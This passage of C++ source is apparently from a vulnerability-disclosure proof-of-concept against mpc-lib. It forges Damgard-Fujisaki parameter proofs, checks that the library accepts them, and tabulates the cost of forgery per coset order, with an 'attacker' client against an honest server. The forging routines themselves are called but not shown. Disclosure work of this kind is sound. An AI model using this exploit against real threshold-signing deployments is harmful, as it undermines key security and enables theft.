static void experiment_G(const df_params& dim1, const df_params& dim2, unsigned threads)
{
    section("G. Tries and time per forgery, measured");
    struct probe
    {
        const df_params* P;
        const char* name;
        uint32_t bits;
        uint32_t target;
        int samples; // on one thread
        int mt_samples; // on all threads
        double expected;
        double* core_ns_per_try;
        size_t* hashed_bytes;
    };
    const probe probes[] = {
        {&dim1, "1 dimension, 16-bit challenge, 14 rounds", 16, 0, 64, 32, std::pow(2.0, 14), &g_core_ns_per_try_dim1, &g_hashed_bytes_dim1},
        {&dim2, "2 dimensions, 40-bit challenge, 17 rounds (the deployed setting)", DEPLOYED_CHALLENGE_BITS, 1, 8, 24, std::pow(2.0, 17),
         &g_core_ns_per_try_dim2, &g_hashed_bytes_dim2},
    };
    for (const probe& p : probes)
    {
        printf("    %s\n", p.name);
        unsigned long long total = 0;
        unsigned long long lowest = ~0ULL;
        unsigned long long highest = 0;
        double seconds = 0;
        int forged = 0;
        for (int i = 0; i < p.samples; ++i)
        {
            const df_forgery f = one_forgery(*p.P, p.bits, p.target, 1);
            if (f.accepted)
            {
                ++forged;
                total += f.trials;
                lowest = std::min(lowest, f.trials);
                highest = std::max(highest, f.trials);
                seconds += f.seconds;
                *p.hashed_bytes = f.hashed_bytes;
            }
        }
        double mt_seconds = 0;
        int mt_forged = 0;
        for (int i = 0; i < p.mt_samples; ++i)
        {
            const df_forgery f = one_forgery(*p.P, p.bits, p.target, threads);
            if (f.accepted)
            {
                ++mt_forged;
                mt_seconds += f.seconds;
            }
        }
        CHECK(forged == p.samples && mt_forged == p.mt_samples,
              "every forged proof was accepted by the library (%d of %d on one thread, %d of %d on %u threads)",
              forged, p.samples, mt_forged, p.mt_samples, threads);
        if (forged && mt_forged)
        {
            printf("        one thread : mean %llu tries per forgery (expected %.0f), min %llu, max %llu; %.1f us per try; %.2f s per forgery\n",
                   total / (unsigned long long)forged, p.expected, lowest, highest, seconds * 1e6 / (double)total, seconds / forged);
            printf("        %u threads: %.2f s per forgery (mean of %d)\n", threads, mt_seconds / mt_forged, mt_forged);
            *p.core_ns_per_try = seconds * 1e9 / (double)total;
            if (p.P == &dim2)
                g_mt_seconds_dim2 = mt_seconds / mt_forged;
        }
    }
}

static void experiment_H(unsigned threads)
{
    section("H. Cost of the forgery, from the measurements in G");
    const struct row
    {
        const char* what;
        double tries;
        int dim;
    } rows[] = {
        {"2 dimensions, 17 rounds: order-2 coset, one s", std::pow(2.0, 17), 2},
        {"2 dimensions, 17 rounds: order-3 coset, one s", std::pow(3.0, 17), 2},
        {"2 dimensions, 17 rounds: order-4 coset, one s", std::pow(4.0, 17), 2},
        {"2 dimensions, 17 rounds: independent order-2 in both s", std::pow(4.0, 17), 2},
        {"1 dimension, 14 rounds: order-2 coset", std::pow(2.0, 14), 1},
        {"1 dimension, 14 rounds: order-4 coset", std::pow(4.0, 14), 1},
        {"1 dimension, 14 rounds: order-8 coset", std::pow(8.0, 14), 1},
    };
    if (g_core_ns_per_try_dim2 <= 0 || g_core_ns_per_try_dim1 <= 0)
    {
        CHECK(false, "cost was not measured");
        return;
    }
    printf("    one try hashes %zu bytes (2 dimensions) / %zu bytes (1 dimension)\n", g_hashed_bytes_dim2, g_hashed_bytes_dim1);
    printf("    %-56s %-11s %-10s %s\n", "target", "tries", "one core", "all threads");
    for (const row& r : rows)
    {
        const double per = (r.dim == 2 ? g_core_ns_per_try_dim2 : g_core_ns_per_try_dim1) * 1e-9;
        printf("    %-56s %-11.4g %-10s %s\n", r.what, r.tries, human_time(r.tries * per).c_str(),
               human_time(r.tries * per / threads).c_str());
    }
    printf("    \"all threads\" is the one-core time divided by the thread count, except where measured:\n");
    if (g_mt_seconds_dim2 > 0)
        printf("    measured on %u threads: 2 dimensions, order-2 coset, %.2f s per forgery\n", threads, g_mt_seconds_dim2);
}

// ==============================================================================
int main(int argc, char** argv)
{
    setvbuf(stdout, nullptr, _IOLBF, 0); // keep progress visible when output is redirected
    cosigner_log_init(lib_log_cb, nullptr);

    std::set<std::string> wanted;
    unsigned runs = 24;
    unsigned threads = std::max(1u, std::thread::hardware_concurrency());
    for (int i = 1; i < argc; ++i)
    {
        const std::string a = argv[i];
        if (a == "-v")
            g_verbose = true;
        else if (a.rfind("runs=", 0) == 0)
            runs = (unsigned)atoi(a.c_str() + 5);
        else if (a.rfind("threads=", 0) == 0)
            threads = (unsigned)atoi(a.c_str() + 8);
        else
            wanted.insert(a);
    }
    const bool all = wanted.empty();
    if (runs == 0)
        runs = 1;
    if (threads == 0)
        threads = 1;

    printf("F-01 PoC -- Damgard-Fujisaki parameter ZKP: a false proof costs 2^17, not 2^128\n");
    printf("  mpc-lib 00ae08b7f1bdbb887aedece384aca2f942aae432, unmodified; OpenSSL %s\n", OPENSSL_VERSION_TEXT);
    printf("  honest party = BAM server id %llu, attacker = client id %llu; %u keygen runs per mode; %u grind threads\n",
           (unsigned long long)SERVER_ID, (unsigned long long)CLIENT_ID, runs, threads);

    // The client's parameter sets.
    df_params dim1, coset_s0, coset_s1, well, both_same, both_indep, order4, order8, order16;
    df_generate(dim1, 1, root_kind::minus_one, root_kind::none);
    df_generate(coset_s0, 2, root_kind::minus_one, root_kind::none);
    df_generate(coset_s1, 2, root_kind::none, root_kind::minus_one);
    df_generate(well, 2, root_kind::none, root_kind::none);
    df_generate(both_same, 2, root_kind::minus_one, root_kind::minus_one);
    df_generate(both_indep, 2, root_kind::indep_a, root_kind::indep_b);
    df_generate(order4, 2, root_kind::none, root_kind::order_d, 4);
    df_generate(order8, 2, root_kind::none, root_kind::order_d, 8);
    df_generate(order16, 2, root_kind::none, root_kind::order_d, 16);

    experiment_A(dim1, coset_s1);
    experiment_B(coset_s1, threads);
    experiment_C(coset_s1, well);
    experiment_D(dim1, threads);
    experiment_E(coset_s1, coset_s0, well, both_same, both_indep, order4, order8, order16);

    for (const curve_desc& c : CURVES)
        if (all || wanted.count(c.tag))
            experiment_F(c.algo, coset_s1, coset_s0, well, runs, threads);

    experiment_G(dim1, coset_s1, threads);
    experiment_H(threads);

    printf("\n==============================================================================\n %d assertions, %d failed\n", g_checks, g_failed);
    if (0 == g_failed)
        printf(" Result: the library under test behaves exactly as this PoC claims, controls included.\n");
    else
        printf(" Result: at least one claim of this PoC does not hold against the library under test.\n");
    printf("==============================================================================\n");
    return g_failed == 0 ? 0 : 1;
}
